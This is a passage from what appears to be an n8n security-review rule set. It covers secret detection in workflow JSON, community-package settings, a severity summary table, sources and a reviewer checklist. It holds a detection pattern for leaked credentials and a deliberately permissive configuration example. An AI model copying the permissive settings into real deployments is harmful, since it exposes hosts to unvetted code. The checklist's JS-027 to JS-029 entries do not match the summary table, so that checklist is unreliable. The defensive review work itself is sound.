{ "nodes": [{ "type": "n8n-nodes-base.httpRequest", "credentials": { "httpRequestAuth": { "id": "cred-id", "name": "Service Auth" } } }] }
```

**Detection hints:** Search in JSON for `Authorization`, `Bearer`, `Basic`, `X-API-Key`, `token=` etc. and classify as secret-in-workflow. n8n explicitly warns against auth headers in HTTP Request nodes after cURL import.

---

### N8N-SEC-SUPPLY-024
**Description:** Community nodes only with a clear policy; disable unverified packages and potentially disable community packages entirely.
**Severity:** HIGH
**Applies to:** Self-hosted primarily (Cloud has limitations on unverified nodes).

**Vulnerable pattern (Permissive):**
```yaml
services:
  n8n:
    environment:
      - N8N_COMMUNITY_PACKAGES_ENABLED=true
      - N8N_UNVERIFIED_PACKAGES_ENABLED=true
```

**Fixed pattern (Restrictive):**
```yaml
services:
  n8n:
    environment:
      - N8N_COMMUNITY_PACKAGES_ENABLED=false
      - N8N_UNVERIFIED_PACKAGES_ENABLED=false
```

**Detection hints:** If community packages are enabled: elevate risk level for the entire stack; community nodes have full access to the host and workflow data per n8n.

## Summary Table

| Rule ID | Short Description | Severity | Applies To |
|---|---|---|---|
| N8N-SEC-EXPR-001 | No `eval`/`Function` on webhook input | CRITICAL | Both |
| N8N-SEC-EXPR-002 | No webhook input in executable code fields | CRITICAL | Both |
| N8N-SEC-EXPR-003 | Validate/normalize input before expression use | HIGH | Both |
| N8N-SEC-CODE-004 | Code node only when built-ins insufficient | MEDIUM | Both |
| N8N-SEC-CODE-005 | Task Runners active + External mode in production | HIGH | Self-hosted |
| N8N-SEC-CODE-006 | Module imports minimally allowlisted, never `*` | HIGH | Self-hosted |
| N8N-SEC-ENV-007 | Block env access in production | HIGH | Self-hosted |
| N8N-SEC-SSRF-008 | No user-controllable URL in HTTP Request node | HIGH | Both |
| N8N-SEC-SSRF-009 | Enable SSRF protection | HIGH | Self-hosted |
| N8N-SEC-SSRF-010 | Hostname allowlist only for own DNS zones | HIGH | Self-hosted |
| N8N-SEC-SSRF-011 | Network egress filter as primary SSRF barrier | HIGH | Self-hosted |
| N8N-SEC-AUTH-012 | Webhook auth not "None" for side effects | HIGH | Both |
| N8N-SEC-AUTH-013 | Auth via Credentials, no token-in-URL | MEDIUM | Both |
| N8N-SEC-AUTH-014 | Rate limit + payload limit for webhooks | MEDIUM | Self-hosted prim. |
| N8N-SEC-CRED-015 | Encryption Key stable/persisted | HIGH | Self-hosted |
| N8N-SEC-CRED-016 | Secrets via `_FILE` + Secrets store, not plaintext | MEDIUM | Self-hosted |
| N8N-SEC-LOG-017 | Minimize execution data on success | HIGH | Self-hosted prim. |
| N8N-SEC-ENV-018 | `$env` not exposed; block env access | HIGH | Self-hosted |
| N8N-SEC-HARDEN-019 | Non-root + minimal host mounts | HIGH | Self-hosted |
| N8N-SEC-HARDEN-020 | Disable Public API if unused | MEDIUM | Self-hosted |
| N8N-SEC-HARDEN-021 | Block dangerous nodes via `NODES_EXCLUDE` | HIGH | Self-hosted |
| N8N-SEC-SUPPLY-022 | No blind import of untrusted workflow JSON | HIGH | Both |
| N8N-SEC-SUPPLY-023 | Remove secrets from workflow JSON | HIGH | Both |
| N8N-SEC-SUPPLY-024 | Community nodes restrictively controlled | HIGH | Self-hosted prim. |
| N8N-SEC-JS-025 | Expression injection via `{{ }}` in Code Nodes | CRITICAL | Both |
| N8N-SEC-JS-026 | Code Node sandbox limits and escape patterns | HIGH | Both |
| N8N-SEC-JS-027 | `$node`/`$credentials` access in Code Nodes | HIGH | Both |
| N8N-SEC-JS-028 | No `eval()`/`new Function()` in Code Nodes | CRITICAL | Both |
| N8N-SEC-JS-029 | `fetch()` in Code Nodes with user URLs (SSRF) | HIGH | Both |

## Sources

- n8n documentation (webhook auth, expressions, code node): https://docs.n8n.io/
- n8n environment variables reference: https://docs.n8n.io/reference/environment-variables.html
- n8n SSRF protection: https://docs.n8n.io/hosting/installation/updating/latest-next-version/
- n8n task runners: https://docs.n8n.io/hosting/installation/upcoming-changes/
- n8n credentials and encryption: https://docs.n8n.io/credentials/
- n8n security hardening: https://docs.n8n.io/hosting/installation/next-steps/
- OWASP SSRF: https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html
- AWS IMDS: https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html

## Rule Checklist — Did you check all of these?

Before finalizing the report, verify each rule was considered:

| Rule-ID | Topic | Checked? |
|---|---|---|
| N8N-SEC-EXPR-001 | No dynamic code execution on webhook input | ☐ |
| N8N-SEC-EXPR-002 | Webhook input not in executable code fields | ☐ |
| N8N-SEC-EXPR-003 | Webhook input validated and normalized | ☐ |
| N8N-SEC-CODE-004 | Code node only when built-in nodes insufficient | ☐ |
| N8N-SEC-CODE-005 | Task Runners with external mode in production | ☐ |
| N8N-SEC-CODE-006 | Minimize module imports in Code node | ☐ |
| N8N-SEC-ENV-007 | Block env variable access in Code node | ☐ |
| N8N-SEC-SSRF-008 | No user-controllable URL in HTTP Request node | ☐ |
| N8N-SEC-SSRF-009 | Enable SSRF protection in self-hosted | ☐ |
| N8N-SEC-SSRF-010 | Hostname allowlist only for own domains | ☐ |
| N8N-SEC-SSRF-011 | Network egress filtering as SSRF barrier | ☐ |
| N8N-SEC-AUTH-012 | Webhooks with side effects need auth | ☐ |
| N8N-SEC-AUTH-013 | Proper Basic/Header auth configuration | ☐ |
| N8N-SEC-AUTH-014 | Webhook rate limiting | ☐ |
| N8N-SEC-CRED-015 | N8N_ENCRYPTION_KEY stable and persisted | ☐ |
| N8N-SEC-CRED-016 | No plaintext secrets in env vars | ☐ |
| N8N-SEC-LOG-017 | Minimize execution data retention | ☐ |
| N8N-SEC-ENV-018 | Block env access; use Credentials/Variables | ☐ |
| N8N-SEC-HARDEN-019 | Non-root containers, minimal host mounts | ☐ |
| N8N-SEC-HARDEN-020 | Disable public REST API when unused | ☐ |
| N8N-SEC-HARDEN-021 | Block dangerous nodes in multi-user | ☐ |
| N8N-SEC-SUPPLY-022 | Never blindly import untrusted workflow JSON | ☐ |
| N8N-SEC-SUPPLY-023 | No secrets in workflow JSON | ☐ |
| N8N-SEC-SUPPLY-024 | Community nodes only with clear policy | ☐ |
| N8N-SEC-JS-025 | Expression injection via JS evaluation | ☐ |
| N8N-SEC-JS-026 | Code node sandbox limits | ☐ |
| N8N-SEC-JS-027 | No eval/Function in Code nodes | ☐ |
| N8N-SEC-JS-028 | No user-controllable URLs in Code node fetch | ☐ |

---
> *Part of the security-review skill — GitHub: MA1503*
